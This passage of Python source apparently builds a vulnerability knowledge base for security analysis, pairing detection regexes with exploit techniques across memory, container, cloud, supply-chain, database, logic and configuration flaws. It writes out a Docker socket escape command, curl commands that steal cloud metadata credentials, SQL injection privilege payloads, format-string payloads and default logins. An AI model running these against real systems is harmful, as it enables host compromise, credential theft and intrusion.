                    description="Pointer used after being freed",
                    languages=["c", "c++"],
                    pattern=r"free\s*\(.*\).*\n.*\*.*=|\*.*->",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="UAF exploitation",
                    description="Exploit use-after-free for code execution",
                    payloads=[
                        "Free object, reallocate with controlled data, trigger vtable call",
                        "Heap feng shui for controlled allocation",
                    ],
                    tools=["ghidra", "gdb", "pwntools"],
                    prerequisites=["UAF confirmed", "Heap layout control"],
                    impact="Arbitrary code execution",
                    difficulty="hard",
                ),
            ],
            crafting_techniques=[],
            chain_links=[
                ChainLink("rce", "enables", "UAF leads to code execution", "Server compromise"),
            ],
        ))

        # Integer Overflow
        self._add(Vulnerability(
            id="integer_overflow",
            name="Integer Overflow",
            category=VulnCategory.MEMORY_CORRUPTION,
            description="Integer overflow enables memory corruption and security boundary bypasses.",
            severity="high",
            cwe="CWE-190",
            tags=["integer_overflow", "memory", "arithmetic", "high"],
            detection_patterns=[
                VulnPattern(
                    name="Unchecked arithmetic",
                    description="Arithmetic operations without overflow checking",
                    languages=["c", "c++", "java", "go"],
                    pattern=r"(size|len|count).*\+.*\*|malloc.*\+",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Integer overflow to buffer overflow",
                    description="Use integer overflow to bypass size checks",
                    payloads=[
                        "Allocate size * count where size*count overflows to small value",
                        "Then write beyond allocated buffer",
                    ],
                    tools=["ghidra", "gdb"],
                    prerequisites=["Arithmetic in allocation", "No overflow check"],
                    impact="Heap buffer overflow, code execution",
                    difficulty="hard",
                ),
            ],
            crafting_techniques=[],
            chain_links=[
                ChainLink("buffer_overflow", "enables", "Integer overflow leads to buffer overflow", "RCE"),
            ],
        ))

        # Format String
        self._add(Vulnerability(
            id="format_string",
            name="Format String Vulnerability",
            category=VulnCategory.MEMORY_CORRUPTION,
            description="Format string vulnerabilities enable memory disclosure and arbitrary memory modification.",
            severity="high",
            cwe="CWE-134",
            tags=["format_string", "printf", "memory", "high"],
            detection_patterns=[
                VulnPattern(
                    name="User input as format string",
                    description="User-controlled input passed as format string",
                    languages=["c", "c++"],
                    pattern=r"printf\s*\(\s*[^\"].*\\$",
                    vulnerable_example="""
void log_message(char *user_input) {
    printf(user_input);  // Format string!
}
""",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Memory disclosure via format string",
                    description="Read stack memory using %x/%p format specifiers",
                    payloads=["%x.%x.%x.%x.%x.%x.%x.%x", "%p"*20],
                    tools=["manual", "gdb"],
                    prerequisites=["Format string confirmed"],
                    impact="Memory disclosure, canary bypass",
                    difficulty="medium",
                ),
                ExploitTechnique(
                    name="Arbitrary write via %n",
                    description="Write to arbitrary memory using %n specifier",
                    payloads=["%n writes the number of characters printed so far"],
                    tools=["manual", "pwntools"],
                    prerequisites=["Format string with %n possible"],
                    impact="Arbitrary memory write, code execution",
                    difficulty="hard",
                ),
            ],
            crafting_techniques=[],
            chain_links=[
                ChainLink("info_disclosure", "enables", "Format string leaks memory", "ASLR bypass"),
                ChainLink("rce", "enables", "Format string %n write can hijack flow", "Code execution"),
            ],
        ))

    def _add_container_cloud_vulns(self):
        """Add container and cloud vulnerabilities."""

        # Container Escape
        self._add(Vulnerability(
            id="container_escape",
            name="Container Escape",
            category=VulnCategory.CONTAINER_CLOUD,
            description="Container escape vulnerabilities enable underlying host system compromise.",
            severity="critical",
            cwe="CWE-250",
            tags=["container", "docker", "escape", "critical"],
            detection_patterns=[
                VulnPattern(
                    name="Privileged container or dangerous mounts",
                    description="Container running with excessive privileges",
                    languages=[],
                    pattern=r"(privileged:\s*true|pid:\s*host|network_mode:\s*host|docker\.sock)",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Docker socket escape",
                    description="Escape via mounted Docker socket",
                    payloads=[
                        "docker -H unix:///var/run/docker.sock run -v /:/host alpine chroot /host",
                    ],
                    tools=["docker"],
                    prerequisites=["Docker socket accessible in container"],
                    impact="Host system compromise",
                    difficulty="medium",
                ),
                ExploitTechnique(
                    name="Kernel exploit escape",
                    description="Exploit kernel vulnerability to escape container",
                    payloads=["Dirty COW (CVE-2016-5195), other kernel exploits"],
                    tools=["custom exploit"],
                    prerequisites=["Kernel vulnerability exists", "Same kernel as host"],
                    impact="Host compromise",
                    difficulty="hard",
                ),
            ],
            crafting_techniques=[
                CraftingTechnique(
                    name="Run container with excessive privileges",
                    description="Configure container with dangerous settings",
                    introduction_patterns=[
                        "Use --privileged flag",
                        "Mount docker.sock inside container",
                        "Use host PID/network namespace",
                    ],
                    conditions=["Container orchestration in use"],
                ),
            ],
            chain_links=[
                ChainLink("host_compromise", "enables", "Container escape leads to host access", "Full infrastructure compromise"),
            ],
        ))

        # Cloud Metadata Exposure
        self._add(Vulnerability(
            id="cloud_metadata",
            name="Cloud Metadata Endpoint Exposure",
            category=VulnCategory.CONTAINER_CLOUD,
            description="Cloud metadata endpoint exposure enables credential theft and privilege escalation.",
            severity="high",
            cwe="CWE-200",
            tags=["cloud", "metadata", "aws", "gcp", "azure", "high"],
            detection_patterns=[
                VulnPattern(
                    name="IMDSv1 accessible",
                    description="Instance Metadata Service v1 accessible without token",
                    languages=[],
                    pattern=r"169\.254\.169\.254",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="AWS metadata credential theft",
                    description="Steal AWS credentials from metadata endpoint",
                    payloads=[
                        "curl http://169.254.169.254/latest/meta-data/iam/security-credentials/",
                        "curl http://169.254.169.254/latest/meta-data/iam/security-credentials/<role-name>",
                    ],
                    tools=["curl", "manual"],
                    prerequisites=["SSRF or direct access", "AWS environment"],
                    impact="Cloud infrastructure compromise",
                    difficulty="easy",
                ),
                ExploitTechnique(
                    name="GCP/Azure metadata theft",
                    description="Steal credentials from GCP/Azure metadata",
                    payloads=[
                        "GCP: curl -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
                        "Azure: curl http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01",
                    ],
                    tools=["curl"],
                    prerequisites=["SSRF or direct access"],
                    impact="Cloud infrastructure compromise",
                    difficulty="easy",
                ),
            ],
            crafting_techniques=[],
            chain_links=[
                ChainLink("ssrf", "prerequisite", "Usually accessed via SSRF", "Cloud credential theft"),
                ChainLink("cloud_admin", "enables", "Stolen credentials grant cloud admin", "Full cloud compromise"),
            ],
        ))

        # Kubernetes Authorization Flaws
        self._add(Vulnerability(
            id="k8s_auth_flaws",
            name="Kubernetes Authorization Flaws",
            category=VulnCategory.CONTAINER_CLOUD,
            description="Kubernetes authorization flaws enable cluster-wide resource compromise.",
            severity="critical",
            cwe="CWE-285",
            tags=["kubernetes", "k8s", "authorization", "critical"],
            detection_patterns=[
                VulnPattern(
                    name="Overly permissive RBAC",
                    description="Kubernetes RBAC roles with excessive permissions",
                    languages=[],
                    pattern=r"(cluster-admin|wildcard|\*).*resources",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Exploit permissive RBAC",
                    description="Use overly permissive RBAC to access cluster resources",
                    payloads=[
                        "kubectl get secrets --all-namespaces",
                        "kubectl auth can-i --list",
                    ],
                    tools=["kubectl"],
                    prerequisites=["Access to kube API", "Permissive RBAC"],
                    impact="Cluster-wide compromise",
                    difficulty="medium",
                ),
            ],
            crafting_techniques=[],
            chain_links=[
                ChainLink("container_escape", "enables", "K8s access can escape to nodes", "Host compromise"),
            ],
        ))

    def _add_supply_chain_vulns(self):
        """Add supply chain vulnerabilities."""

        # Dependency Confusion
        self._add(Vulnerability(
            id="dependency_confusion",
            name="Dependency Confusion",
            category=VulnCategory.SUPPLY_CHAIN,
            description="Dependency confusion enables execution of attacker-controlled application dependencies.",
            severity="high",
            cwe="CWE-829",
            tags=["dependency", "supply_chain", "npm", "pip", "high"],
            detection_patterns=[
                VulnPattern(
                    name="Internal package names published publicly",
                    description="Package names that could be confused with internal packages",
                    languages=[],
                    pattern=r"(package\.json|requirements\.txt|setup\.py).*internal",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Publish malicious package with higher version",
                    description="Publish package with same name as internal package",
                    payloads=[
                        "Publish 'internal-utils' to PyPI with version 99.0.0",
                        "Include malicious setup.py that executes code on install",
                    ],
                    tools=["pip", "npm", "custom"],
                    prerequisites=["Internal package name known", "Public registry access"],
                    impact="Code execution during build/install",
                    difficulty="medium",
                ),
            ],
            crafting_techniques=[],
            chain_links=[
                ChainLink("rce", "enables", "Malicious dependency executes code", "Build pipeline compromise"),
            ],
        ))

        # Insecure Build Scripts
        self._add(Vulnerability(
            id="insecure_build",
            name="Insecure Build Scripts",
            category=VulnCategory.SUPPLY_CHAIN,
            description="Insecure build scripts enable malicious software supply-chain injection.",
            severity="high",
            cwe="CWE-829",
            tags=["build", "ci_cd", "supply_chain", "high"],
            detection_patterns=[
                VulnPattern(
                    name="Build script downloads and executes remote code",
                    description="Build scripts fetching and running external code",
                    languages=[],
                    pattern=r"(curl|wget).*\|\s*(bash|sh|python|node)",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Compromise build dependency",
                    description="Compromise a dependency used during build",
                    payloads=[
                        "Publish updated version of build tool with backdoor",
                        "Compromise CI/CD pipeline credentials",
                    ],
                    tools=["custom"],
                    prerequisites=["Build process understood", "Dependency controllable"],
                    impact="Persistent supply chain compromise",
                    difficulty="hard",
                ),
            ],
            crafting_techniques=[],
            chain_links=[
                ChainLink("rce", "enables", "Build compromise leads to code execution", "Widespread compromise"),
            ],
        ))

    def _add_database_vulns(self):
        """Add database vulnerabilities."""

        # Database Privilege Escalation
        self._add(Vulnerability(
            id="db_priv_esc",
            name="Database Privilege Escalation",
            category=VulnCategory.DATABASE,
            description="Database privilege escalation enables unauthorized administrative database control.",
            severity="high",
            cwe="CWE-269",
            tags=["database", "privilege", "escalation", "high"],
            detection_patterns=[
                VulnPattern(
                    name="Application DB user with excessive privileges",
                    description="Application database user has more privileges than needed",
                    languages=[],
                    pattern=r"(GRANT\s+ALL|SUPERUSER|DBA|sysadmin)",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Escalate via SQL injection",
                    description="Use SQLi to escalate database privileges",
                    payloads=[
                        "'; GRANT ALL PRIVILEGES TO app_user--",
                        "'; EXEC sp_addsrvrolemember 'app_user', 'sysadmin'--",
                    ],
                    tools=["sqlmap", "manual"],
                    prerequisites=["SQL injection found", "DB user can GRANT"],
                    impact="Full database admin control",
                    difficulty="medium",
                ),
            ],
            crafting_techniques=[],
            chain_links=[
                ChainLink("sql_injection", "prerequisite", "Needs SQLi entry point", "DB admin access"),
                ChainLink("data_breach", "enables", "DB admin access to all data", "Mass data theft"),
            ],
        ))

        # Stored Procedure Injection
        self._add(Vulnerability(
            id="sproc_injection",
            name="Stored Procedure Injection",
            category=VulnCategory.DATABASE,
            description="Stored procedure injection enables unauthorized database-side code execution.",
            severity="high",
            cwe="CWE-89",
            tags=["stored_procedure", "database", "injection", "high"],
            detection_patterns=[
                VulnPattern(
                    name="Dynamic SQL in stored procedures",
                    description="Stored procedures building dynamic SQL from parameters",
                    languages=["sql"],
                    pattern=r"(EXEC|EXECUTE)\s*\(.*\+",
                ),
            ],
            exploit_techniques=[],
            crafting_techniques=[],
            chain_links=[
                ChainLink("sql_injection", "related_to", "Similar injection pattern", "DB compromise"),
            ],
        ))

    def _add_business_logic_vulns(self):
        """Add business logic vulnerabilities."""

        # Business Logic Flaws
        self._add(Vulnerability(
            id="business_logic",
            name="Business Logic Flaws",
            category=VulnCategory.BUSINESS_LOGIC,
            description="Business logic flaws enable unauthorized administrative financial operations.",
            severity="high",
            cwe="CWE-840",
            tags=["business_logic", "workflow", "bypass", "high"],
            detection_patterns=[
                VulnPattern(
                    name="Missing workflow state validation",
                    description="State transitions not properly validated",
                    languages=["python", "javascript", "java"],
                    pattern=r"(status|state|step).*update|transition",
                ),
                VulnPattern(
                    name="Price/amount from client",
                    description="Financial values taken from client input",
                    languages=["python", "javascript"],
                    pattern=r"(price|amount|total|cost).*request\.(json|form|body)",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Price manipulation",
                    description="Modify price/amount in request",
                    payloads=[
                        '{"price": 0.01}',
                        '{"amount": -100}',
                        '{"quantity": 0}',
                    ],
                    tools=["burp", "manual"],
                    prerequisites=["Financial operation found", "Client-controlled values"],
                    impact="Financial fraud",
                    difficulty="easy",
                ),
                ExploitTechnique(
                    name="Workflow step skip",
                    description="Skip workflow steps by direct state transition",
                    payloads=[
                        "Send request to final step directly",
                        "Modify step number in request",
                    ],
                    tools=["burp"],
                    prerequisites=["Multi-step workflow"],
                    impact="Bypass security checks",
                    difficulty="medium",
                ),
            ],
            crafting_techniques=[],
            chain_links=[
                ChainLink("priv_esc", "enables", "Business logic flaws can escalate privileges", "Admin operations"),
            ],
        ))

        # Race Conditions
        self._add(Vulnerability(
            id="race_condition",
            name="Race Conditions",
            category=VulnCategory.RACE_CONDITION,
            description="Race conditions enable unauthorized file replacement and privilege escalation.",
            severity="medium",
            cwe="CWE-362",
            tags=["race", "tocfou", "concurrency", "medium"],
            detection_patterns=[
                VulnPattern(
                    name="Check-then-act without lock",
                    description="Time-of-check to time-of-use patterns",
                    languages=["python", "javascript", "java"],
                    pattern=r"(if.*exists|if.*check).*\n.*(open|write|delete|update)",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="TOCTOU race for file replacement",
                    description="Replace file between check and use",
                    payloads=[
                        "Send many parallel requests to win race condition",
                        "Use symlinks to redirect file operations",
                    ],
                    tools=["custom script", "parallel requests"],
                    prerequisites=["TOCTOU pattern identified"],
                    impact="Arbitrary file operations",
                    difficulty="hard",
                ),
                ExploitTechnique(
                    name="Balance/quota race",
                    description="Exploit race in financial operations",
                    payloads=["Send parallel withdrawal requests to exceed balance"],
                    tools=["custom script", "turbo intruder"],
                    prerequisites=["Financial operation", "No locking"],
                    impact="Financial fraud",
                    difficulty="medium",
                ),
            ],
            crafting_techniques=[],
            chain_links=[
                ChainLink("priv_esc", "enables", "Race conditions can escalate privileges", "Admin access"),
            ],
        ))

        # Insecure Direct Object References
        self._add(Vulnerability(
            id="idor",
            name="Insecure Direct Object References",
            category=VulnCategory.AUTHORIZATION,
            description="Insecure direct object references expose other users' private records.",
            severity="medium",
            cwe="CWE-639",
            tags=["idor", "authorization", "horizontal", "medium"],
            detection_patterns=[
                VulnPattern(
                    name="Object ID from user input without ownership check",
                    description="Direct object reference without authorization check",
                    languages=["python", "javascript", "java"],
                    pattern=r"(get|find|fetch).*by.*id.*request\.(args|params|json)",
                    vulnerable_example="""
@app.route('/api/users/<user_id>')
def get_user(user_id):
    # No check that user_id belongs to current user!
    user = User.query.get(user_id)
    return jsonify(user.to_dict())
""",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Horizontal privilege escalation",
                    description="Access other users' data by changing object IDs",
                    payloads=["Change user_id from 12345 to 12346, 12347, etc."],
                    tools=["burp", "manual", "ffuf"],
                    prerequisites=["Object ID in URL/parameter"],
                    impact="Access to other users' private data",
                    difficulty="easy",
                ),
            ],
            crafting_techniques=[],
            chain_links=[
                ChainLink("data_breach", "enables", "IDOR exposes private records", "Mass data access"),
            ],
        ))

    def _add_configuration_vulns(self):
        """Add configuration vulnerabilities."""

        # Insecure Configuration
        self._add(Vulnerability(
            id="insecure_config",
            name="Insecure Service Configuration",
            category=VulnCategory.CONFIGURATION,
            description="Insecure service configuration permits unauthorized administrative server access.",
            severity="high",
            cwe="CWE-16",
            tags=["configuration", "debug", "default", "high"],
            detection_patterns=[
                VulnPattern(
                    name="Debug mode enabled",
                    description="Debug/development mode in production",
                    languages=["python", "javascript", "java"],
                    pattern=r"(DEBUG\s*=\s*True|debug:\s*true|FLASK_ENV.*development)",
                ),
                VulnPattern(
                    name="Default credentials",
                    description="Default or hardcoded credentials in config",
                    languages=[],
                    pattern=r"(admin:admin|root:root|password:\s*['\"]?password)",
                ),
                VulnPattern(
                    name="Exposed admin interfaces",
                    description="Admin panels or debug endpoints accessible",
                    languages=[],
                    pattern=r"(/admin|/debug|/console|/phpmyadmin|/server-status)",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Access debug endpoints",
                    description="Access debug/development endpoints for info disclosure",
                    payloads=["/debug", "/console", "/actuator", "/server-status"],
                    tools=["curl", "ffuf"],
                    prerequisites=["Debug mode enabled"],
                    impact="Information disclosure, potential RCE",
                    difficulty="easy",
                ),
                ExploitTechnique(
                    name="Default credential login",
                    description="Login with default credentials",
                    payloads=["admin:admin", "admin:password", "root:root"],
                    tools=["hydra", "manual"],
                    prerequisites=["Default credentials not changed"],
                    impact="Administrative access",
                    difficulty="easy",
                ),
            ],
            crafting_techniques=[],
            chain_links=[
                ChainLink("auth_bypass", "enables", "Insecure config bypasses auth", "Admin access"),
                ChainLink("rce", "enables", "Debug endpoints may allow RCE", "Code execution"),
            ],
        ))

        # Hardcoded Credentials
        self._add(Vulnerability(
            id="hardcoded_creds",
            name="Hardcoded Credentials",
            category=VulnCategory.CONFIGURATION,
            description="Hardcoded infrastructure credentials enable unauthorized server administration.",
            severity="high",
            cwe="CWE-798",
            tags=["hardcoded", "credentials", "secret", "high"],
            detection_patterns=[
                VulnPattern(
                    name="Credentials in source code",
                    description="Passwords, API keys, or tokens hardcoded in source",
                    languages=["python", "javascript", "java", "go"],
                    pattern=r"(password|secret|api_key|token|private_key)\s*=\s*['\"][^'\"]{8,}['\"]",
                    vulnerable_example="""
# config.py
DB_PASSWORD = "SuperSecret123!"
API_KEY = "sk-xxxxxxxxxxxxxxxxxxxxx"
AWS_SECRET = "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
""",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Extract credentials from source",
                    description="Find and use hardcoded credentials",
                    payloads=["Search source for password, secret, key, token patterns"],
                    tools=["grep", "trufflehog", "gitrob"],
                    prerequisites=["Source code access"],
                    impact="Unauthorized access to services",
                    difficulty="easy",
                ),
            ],
            crafting_techniques=[],
            chain_links=[
                ChainLink("auth_bypass", "enables", "Hardcoded creds bypass auth", "Service access"),
                ChainLink("lateral_movement", "enables", "Reuse creds across services", "Network pivot"),
            ],
        ))

    def _add_privilege_escalation_vulns(self):
        """Add privilege escalation vulnerabilities."""

        # Privilege Escalation
        self._add(Vulnerability(
            id="priv_esc",
            name="Privilege Escalation",
            category=VulnCategory.PRIVILEGE_ESCALATION,
            description="Improper privilege escalation grants unauthorized administrative capabilities.",
            severity="critical",
            cwe="CWE-269",
            tags=["priv_esc", "escalation", "admin", "critical"],
            detection_patterns=[
                VulnPattern(
                    name="Missing role checks",
                    description="Operations without proper role/permission validation",
                    languages=["python", "javascript", "java"],
                    pattern=r"(delete|update|admin|modify).*without.*(role|permission|check)",
                ),
                VulnPattern(
                    name="SUID binaries",
                    description="SUID binaries that can be exploited",
                    languages=["c", "bash"],
                    pattern=r"(chmod.*\+s|setuid|suid)",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Vertical privilege escalation",
                    description="Escalate from user to admin",
                    payloads=[
                        "Modify role in JWT token",
                        "Access admin endpoints without auth",
                        "Exploit IDOR to modify other users' roles",
                    ],
                    tools=["burp", "manual"],
                    prerequisites=["Low-privilege access"],
                    impact="Administrative access",
                    difficulty="medium",
                ),
                ExploitTechnique(
                    name="SUID exploitation",
                    description="Exploit SUID binaries for root access",
                    payloads=["Find SUID binaries with GTFOBins techniques"],
                    tools=["find", "gtfobins"],
                    prerequisites=["SUID binary found", "Shell access"],
                    impact="Root access",
                    difficulty="medium",
                ),
            ],
            crafting_techniques=[],
            chain_links=[
                ChainLink("rce", "enables", "Privilege escalation can lead to RCE", "Full compromise"),
                ChainLink("data_breach", "enables", "Admin access to all data", "Mass data theft"),
            ],
        ))

        # Improper Privilege Dropping
        self._add(Vulnerability(
            id="priv_drop",
            name="Improper Privilege Dropping",
            category=VulnCategory.PRIVILEGE_ESCALATION,
            description="Improper privilege dropping exposes privileged operating system capabilities.",
            severity="high",
            cwe="CWE-271",
            tags=["privilege", "drop", "capabilities", "high"],
            detection_patterns=[
                VulnPattern(
                    name="Process runs with excessive privileges",
                    description="Service running as root or with unnecessary capabilities",
                    languages=[],
                    pattern=r"(User=root|run_as.*root|capabilities.*ADD)",
                ),
            ],
            exploit_techniques=[],
            crafting_techniques=[],
            chain_links=[
                ChainLink("priv_esc", "related_to", "Related privilege issue", "System compromise"),
            ],
        ))

    def _add_information_disclosure_vulns(self):
        """Add information disclosure vulnerabilities."""

        # Sensitive Data Exposure
        self._add(Vulnerability(
            id="info_disclosure",
            name="Sensitive Information Disclosure",
            category=VulnCategory.INFORMATION_DISCLOSURE,
            description="Information disclosure exposes credentials, tokens, and system internals.",
            severity="medium",
            cwe="CWE-200",
            tags=["info_disclosure", "leak", "credentials", "medium"],
            detection_patterns=[
                VulnPattern(
                    name="Verbose error messages",
                    description="Error messages revealing internal information",
                    languages=["python", "javascript", "java"],
                    pattern=r"(traceback|stack_trace|debug.*info|internal.*error)",
                ),
                VulnPattern(
                    name="Exposed .env or config files",
                    description="Configuration files accessible via web",
                    languages=[],
                    pattern=r"(\.env|config\.py|settings\.py|web\.config)",
                ),
                VulnPattern(
                    name="Directory listing enabled",
                    description="Web server directory listing enabled",
                    languages=[],
                    pattern=r"(Index of|Directory listing for)",
                ),
            ],
            exploit_techniques=[
                ExploitTechnique(
                    name="Error message information gathering",
                    description="Trigger errors to reveal internal information",
                    payloads=["Send malformed input to trigger verbose errors"],
                    tools=["manual", "burp"],
                    prerequisites=["Verbose errors enabled"],
                    impact="Internal path disclosure, framework version, stack traces",
                    difficulty="easy",
                ),
                ExploitTechnique(
                    name="Access exposed config files",
                    description="Access .env, config, or backup files",
                    payloads=["/.env", "/.git/config", "/config.py", "/backup.sql"],
                    tools=["curl", "ffuf"],
                    prerequisites=["Config files accessible"],
                    impact="Credential theft, source code disclosure",
                    difficulty="easy",
                ),
            ],
            crafting_techniques=[],
            chain_links=[
                ChainLink("auth_bypass", "enables", "Leaked credentials enable auth bypass", "Account access"),
                ChainLink("source_disclosure", "enables", "Source code disclosure reveals more vulns", "Deep analysis"),
            ],
        ))

        # Insecure Logging
        self._add(Vulnerability(
            id="insecure_logging",
            name="Insecure Logging",
            category=VulnCategory.INFORMATION_DISCLOSURE,
            description="Insecure logging handlers enable sensitive credential and token exposure.",
            severity="medium",
            cwe="CWE-532",
            tags=["logging", "credentials", "exposure", "medium"],
            detection_patterns=[
                VulnPattern(
                    name="Logging sensitive data",
                    description="Passwords, tokens, or PII written to logs",
                    languages=["python", "javascript", "java"],
                    pattern=r"(log|logger|print)\s*\(.*(password|token|secret|key|credential)",
                ),
            ],
            exploit_techniques=[],
            crafting_techniques=[],
            chain_links=[
                ChainLink("credential_theft", "enables", "Logged credentials can be stolen", "Auth bypass"),
            ],
        ))